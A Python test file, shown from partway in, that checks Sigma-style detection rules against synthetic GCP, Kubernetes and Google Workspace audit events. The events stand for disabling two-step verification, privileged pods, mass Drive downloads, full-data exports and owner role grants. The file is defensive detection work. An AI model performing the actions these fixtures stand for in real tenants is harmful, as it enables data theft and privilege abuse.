    "Google Workspace Mail Protection Turned Off": ([ws("admin", SETTINGS, SETTING_NAME="AttachmentDeepScanningSettingsProto deep_scanning_enabled", NEW_VALUE="false")], [ws("admin", SETTINGS, SETTING_NAME="AttachmentDeepScanningSettingsProto deep_scanning_enabled", NEW_VALUE="true")]),
    "Google Workspace Application Allowed to Manage the Directory or Vault": ([ws("token", "authorize", scope="https://www.googleapis.com/auth/admin.directory.user")], [ws("token", "authorize", scope="https://www.googleapis.com/auth/calendar")]),
    "Google Workspace Two-Step Verification Turned Off by a User": ([ws("user_accounts", "2sv_disable")], [ws("user_accounts", "2sv_enroll")]),
    "Google Workspace Custom Administrator Role Created": ([ws("admin", "CREATE_ROLE", ROLE_NAME="r")], [ws("admin", "CREATE_GROUP")]),
    "Google Workspace Outside Account Added to a Group": ([ws("admin", "ADD_GROUP_MEMBER", USER_EMAIL="eve@other.example", GROUP_EMAIL="g@example.org")], [ws("admin", "ADD_GROUP_MEMBER", USER_EMAIL="eve@example.org", GROUP_EMAIL="g@example.org")]),
    "Google Workspace All Files Given to Another User": ([ws("admin", "CREATE_DATA_TRANSFER_REQUEST")], [ws("admin", "CREATE_USER")]),
    "Google Workspace Many Files Downloaded From Drive": (many(100, lambda i: ws("drive", "download", at=i, doc_id=f"d{i}")), many(150, lambda i: ws("drive", "download", at=i, doc_id="d"))),
}
_RANK = {"low": 1, "medium": 2, "high": 3}

import test_rule_examples as more  # noqa: E402


class Rules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.old = S.RULE_DIRS
        cls.docs = {}
        for f in sorted(os.listdir(S.GCP_BUNDLED)):
            with open(os.path.join(S.GCP_BUNDLED, f), encoding="utf-8") as h:
                cls.docs.update({d["title"]: d for d in yaml.safe_load_all(h)})
        S.RULE_DIRS = (S.GCP_BUNDLED,)

    @classmethod
    def tearDownClass(cls):
        S.RULE_DIRS = cls.old

    def found(self, *rows):
        """{rule: level} of what the reader says about these rows"""
        out, _ = X._read_piece("c", "r", "\n".join(json.dumps(r) for r in rows), lambda *a, **k: None, use_model=False)
        got = {}
        for r in out:
            for d in r["n"].get("detected_by") or []:
                if d.startswith("sigma"):
                    got[d.split(": ", 1)[1]] = r["n"].get("severity")
        return got

    def test_each_rule_has_its_two_examples_and_fires(self):
        shown = {t for t in self.docs if not t.endswith("(counted event)")}
        self.assertEqual(shown - {e["title"] for e in more.EXAMPLES}, set(RULES))     # tests/test_rule_examples.py runs the others
        for title, (hits, _) in RULES.items():
            level = self.docs[title]["level"]
            counted = "correlation" in self.docs[title]
            for rows in ([hits] if counted else [[r] for r in hits]):
                with self.subTest(title):
                    got = self.found(*rows)
                    self.assertIn(title, got)
                    self.assertGreaterEqual(_RANK[got[title]], _RANK[level])

    def test_ordinary_work_is_quiet(self):
        for title, (_, quiet) in RULES.items():
            with self.subTest(title):
                self.assertNotIn(title, self.found(*quiet))

    def test_the_api_servers_own_log(self):
        for title, (hits, quiet) in RULES.items():
            if title.startswith("Kubernetes") and "correlation" not in self.docs[title]:
                with self.subTest(title):
                    self.assertIn(title, self.found(as_audit(hits[0])))
                    self.assertNotIn(title, self.found(*map(as_audit, quiet)))
        aks = {"category": "kube-audit", "operationName": "Microsoft.ContainerService/x", "properties": {"log": json.dumps(as_audit(gke("create", PODS, pod(PRIV))))}}
        self.assertIn("Kubernetes Privileged Pod Deployed", self.found(aks))

    def test_workspace_events_in_cloud_logging(self):
        for title, (hits, _) in RULES.items():
            if title.startswith("Google Workspace") and hits[0]["id"]["applicationName"] == "admin":
                with self.subTest(title):
                    self.assertIn(title, self.found(ws_logged(hits[0])))

    def test_other_exports_of_the_same_event(self):
        row = iam("owner", "user:eve@example.org")
        p, title = row["protoPayload"], "GCP Owner, Editor or IAM Administrator Role Granted"
        bigquery = {**{k: v for k, v in row.items() if k != "protoPayload"}, "protopayload_auditlog": {**{k: v for k, v in p.items() if k != "serviceData"}, "servicedata_v1_iam": p["serviceData"]}}
        for name, r in {"Pub/Sub": {"data": row}, "BigQuery": bigquery}.items():
            with self.subTest(name):
                self.assertIn(title, self.found(r))

    def test_a_pipelines_ordinary_deploy_is_quiet(self):
        """Terraform and Helm under a service account, with SigmaHQ's rules too: nothing above low."""
        k = lambda verb, path, req=None: gke(verb, path, req, who=SA, agent="Helm/3")  # noqa: E731
        rbac = "rbac.authorization.k8s.io/v1/namespaces/shop/"
        rows = [k("create", "core/v1/namespaces/shop", {}), k("create", "core/v1/namespaces/shop/serviceaccounts/s", {}), k("list", "core/v1/secrets"), k("create", "core/v1/namespaces/shop/secrets/s", {}),
                k("patch", DEPLOY, template(pod())), k("create", "batch/v1/namespaces/shop/cronjobs/c", template(pod({"command": ["backup", "--all"]}), True)), k("create", rbac + "roles/r", role(["get", "list", "watch"], ["pods", "configmaps"])),
                k("create", rbac + "rolebindings/b", binding("shop", "s")), k("create", "admissionregistration.k8s.io/v1/validatingwebhookconfigurations/w", {}), k("delete", "batch/v1/namespaces/shop/jobs/j"),
                iam("logging.viewer", "user:eve@example.org", who=SA), iam("iam.workloadIdentityUser", "serviceAccount:proj.svc.id.goog[shop/s]", service="iam.googleapis.com", method="google.iam.admin.v1.SetIAMPolicy", who=SA),
                gcp("google.iam.admin.v1.CreateServiceAccount", "iam.googleapis.com", who=SA), gcp("storage.buckets.create", "storage.googleapis.com", who=SA), gcp("storage.buckets.update", "storage.googleapis.com", who=SA),
                compute("firewalls.insert", req={"sourceRanges": ["0.0.0.0/0"], "alloweds": [{"IPProtocol": "tcp", "ports": ["443"]}]}, who=SA), compute("firewalls.patch", req={"sourceRanges": ["10.0.0.0/8"]}, who=SA),
                compute("instances.insert", "projects/proj/zones/z1/instances/i", {}, who=SA), token(who=SA), gcp("google.cloud.run.v2.Services.UpdateService", "run.googleapis.com", who=SA),
                gcp("cloudsql.instances.create", "cloudsql.googleapis.com", who=SA, req={"body": {"settings": {}}}), gcp("google.api.serviceusage.v1.ServiceUsage.EnableService", "serviceusage.googleapis.com", "projects/1/services/compute.googleapis.com", who=SA)]
        rows += [k("delete", f"apps/v1/namespaces/shop/deployments/d{i}") for i in range(20)]
        folders = (S.GCP_BUNDLED, *(os.path.join(S.SIGMAHQ, "rules", *f) for f in (("cloud", "gcp"), ("application", "kubernetes"))))
        try:
            S.RULE_DIRS = folders
            self.assertEqual({t: v for t, v in self.found(*rows).items() if v != "low"}, {})
        finally:
            S.RULE_DIRS = (S.GCP_BUNDLED,)

    def test_the_platforms_own_work_is_context(self):
        row = lambda who: gke("create", PODS, pod(PRIV), who=who)  # noqa: E731
        self.assertEqual(self.found(row(BOB))["Kubernetes Privileged Pod Deployed"], "medium")
        self.assertEqual(self.found(row("service-1@evil.iam.gserviceaccount.com"))["Kubernetes Privileged Pod Deployed"], "medium", "anybody can take such a name")
        attach = lambda who: gke("create", PODS + "/attach", who=who)  # noqa: E731
        self.assertEqual(self.found(attach(GKE_AGENT)), {"Kubernetes Attach to a Container": "low"}, "lowered, not hidden")
        self.assertEqual(self.found(attach(BOB)), {"Kubernetes Attach to a Container": "medium"})

    def test_odd_values_break_nothing(self):
        odd = [None, "", "x", 0, 7, True, [], {}, "[", '[{"a": 1}, {"b', ["a", 1], {"a": {"b": 1}}, "projects/p", "allow", "v1"]
        rows = [r for hits, quiet in RULES.values() for r in (*hits[:3], *quiet[:3])]
        n = 0
        for i, r in enumerate(rows):
            for shape in (r, {"data": r}, as_audit(r) if r.get("resource", {}).get("type") == "k8s_cluster" else r):
                flat = X._flat(shape)
                keys = list(flat)
                for j in range(12):
                    if j:                                  # one field gone, one with an odd value
                        flat = {k: v for k, v in X._flat(shape).items() if k != keys[(i * 7 + j * 3) % len(keys)]}
                        flat[keys[(i * 5 + j) % len(keys)]] = odd[(i + j) % len(odd)]
                    self.assertIsInstance(lib._facts(flat), dict)
                    self.assertIsInstance(X.sigma_event(flat), dict)
                    n += 1
        self.assertGreater(n, 5000)

class Reading(unittest.TestCase):
    def test_a_log_name_with_an_operation_is_no_windows_event(self):
        for row in (gke("get", PODS), gcp("storage.buckets.get", "storage.googleapis.com")):
            products = {p for p, _, _ in S.profiles(X.sigma_event(X._flat(row)))}
            self.assertNotIn("windows", products)
            self.assertIn("gcp", products)
        self.assertIn(("windows", None, "security"), S.profiles({"LogName": "Security", "Id": 4625}))

    def test_a_request_of_a_cluster_under_the_servers_names(self):
        ev = X.sigma_event(X._flat(gke("get", "core/v1/namespaces/shop/pods/p/exec")))
        self.assertEqual([ev[k] for k in ("verb", "objectRef.resource", "objectRef.subresource", "objectRef.namespace", "objectRef.name", "user.username")],
                         ["create", "pods", "exec", "shop", "p", BOB], "exec over WebSocket is a GET")
        for path, want in {"core/v1/namespaces/shop": ("namespaces", None, "shop"), "core/v1/namespaces/shop/status": ("namespaces", None, "shop"), "core/v1/nodes": ("nodes", None, None),
                           "apps/v1/namespaces/shop/deployments": ("deployments", "shop", None)}.items():
            ev = X.sigma_event(X._flat(gke("get", path)))
            self.assertEqual((ev["objectRef.resource"], ev.get("objectRef.namespace"), ev.get("objectRef.name")), want, path)

    def test_the_time_is_the_clusters_own(self):
        """A log shipper that starts late stamps old requests with its own time."""
        row = {"@timestamp": "2026-12-20T12:40:00Z", "k8s": {"audit": as_audit(gke("get", "core/v1/namespaces/a/pods/p"))}}
        row["k8s"]["audit"] |= {"requestReceivedTimestamp": "2026-12-20T12:00:05.000001Z", "stageTimestamp": "2026-12-20T12:00:05.010001Z"}
        out, _ = X._read_piece("c", "r", "\n".join(json.dumps(row) for _ in range(3)), lambda *a, **k: None, use_model=False)
        self.assertEqual({r["n"]["ts"][:19] for r in out if r["n"].get("ts")}, {"2026-12-20T12:00:05"})

    def test_the_row_stays_as_it_is(self):
        flat = X._flat(gke("create", PODS, pod(PRIV)))
        before = dict(flat)
        X.sigma_event(flat)
        self.assertEqual(flat, before)

    def test_the_table_of_the_admin_console(self):
        """A person downloads a CSV with the names of the page. The API writes other names."""
        def said(head, *row):
            table = "\n".join(",".join(f'"{c}"' for c in r) for r in (head, row, row))
            out = X._read_piece("c", "r", table, lambda *a, **k: None, use_model=False)[0]
            return {d.split(": ", 1)[1] for r in out for d in r["n"].get("detected_by") or [] if d.startswith("sigma")}
        head, at, who = ("Date", "Event", "Description", "Actor", "IP address"), "2026-12-20T10:00:00+02:00", ("it@corp.example", "203.0.113.7")
        for event, title in {"User List Download": "Google Workspace List of All Users Downloaded", "Customer Takeout Created": "Google Workspace Export of All Data",
                             "Batch Delete Operation Performed": "Google Workspace Security Alerts Deleted"}.items():
            self.assertIn(title, said(head, at, event, "x", *who))
        self.assertIn("Google Workspace Sign-in With a Backup Code", said((*head, "Challenge type"), at, "Successful login", "x", *who, "Backup code"))
        self.assertIn("Google Workspace Mail Program Got the Whole Mailbox", said(("Date", "Event", "Application name", "Scope", "User"), at, "Authorize", "Mozilla Thunderbird", "https://mail.google.com/", who[0]))
        for event in ("Download", "Authorize", "Successful login"):        # another product has these names too
            row = dict(zip(("Date", "Event", "Description", "Actor", "IP address"), (at, event, "x", *who)))
            self.assertNotIn("intact.cloud", X.sigma_event(X._flat(row)))

    def test_the_rules_are_generic_and_say_their_source(self):
        for f in os.listdir(S.GCP_BUNDLED):
            with open(os.path.join(S.GCP_BUNDLED, f), encoding="utf-8") as h:
                docs = list(yaml.safe_load_all(h))
            self.assertEqual(len({d["id"] for d in docs}), len(docs))
            for d in docs:
                rules = [r for r in d.get("references") or [] if "stratus-red-team" not in r and "attack.mitre.org" not in r]
                self.assertEqual("condition adapted" in d["author"], bool(rules), d["title"])
                self.assertFalse(re.search(r"stratus|(?<![\w.])\d{10,}", json.dumps(d.get("detection") or {})), d["title"])


class ListsInACsv(unittest.TestCase):
    def test_a_list_that_is_a_cell_with_json_text(self):
        row = {"protoPayload.serviceName": "compute.googleapis.com", "protoPayload.methodName": "v1.compute.firewalls.insert", "protoPayload.resourceName": "projects/p/global/firewalls/x",
               "protoPayload.authenticationInfo.principalEmail": "ann@example.com", "protoPayload.request.direction": "INGRESS",
               "protoPayload.request.sourceRanges": '["10.0.0.0/8", "0.0.0.0/0"]', "protoPayload.request.alloweds": '[{"IPProtocol": "all"}]'}
        self.assertEqual("admin", X.sigma_event(X._flat(row)).get("intact.open"))
        self.assertIsNone(X.sigma_event(X._flat({**row, "protoPayload.request.sourceRanges": '["10.0.0.0/8"]'})).get("intact.open"))


if __name__ == "__main__":
    unittest.main()
